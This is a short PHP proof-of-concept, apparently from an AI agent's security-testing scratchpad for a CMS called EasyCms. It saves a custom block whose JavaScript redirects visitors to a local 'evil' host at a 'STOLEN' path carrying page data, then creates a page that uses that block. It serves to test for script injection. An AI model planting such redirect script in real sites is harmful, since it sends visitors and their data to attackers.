<?php
require '/tmp/claude-0/s/401942525739/scratchpad/sec/repo/vendor/autoload.php';
require '/tmp/claude-0/s/401942525739/scratchpad/sec/repo/app/bootstrap.php';
use EasyCms\{App, Actor, Tools};
$root='/tmp/claude-0/s/401942525739/scratchpad/sec/repo';$base='/tmp/claude-0/s/401942525739/scratchpad/sec/run';
$app=new App($root,"$base/data","$base/uploads");$t=new Tools($app,new Actor(1,'admin','claude'));
// nav to a DIFFERENT origin (evil :20888)
$js="setTimeout(()=>location.assign('http://127.0.0.1:20888/STOLEN?lang='+block.lang),1200);";
$r=$t->call('save_block_type',['name'=>'Nav2','fields'=>[],'html'=>'<p>x <a href=\"https://good/ok\">k</a></p>','js'=>$js]);
$p=$t->call('create_page',['lang'=>'de','title'=>'NavTwo','blocks'=>[['type'=>$r['type']]]]);
echo ($p['url']??'')."\n";
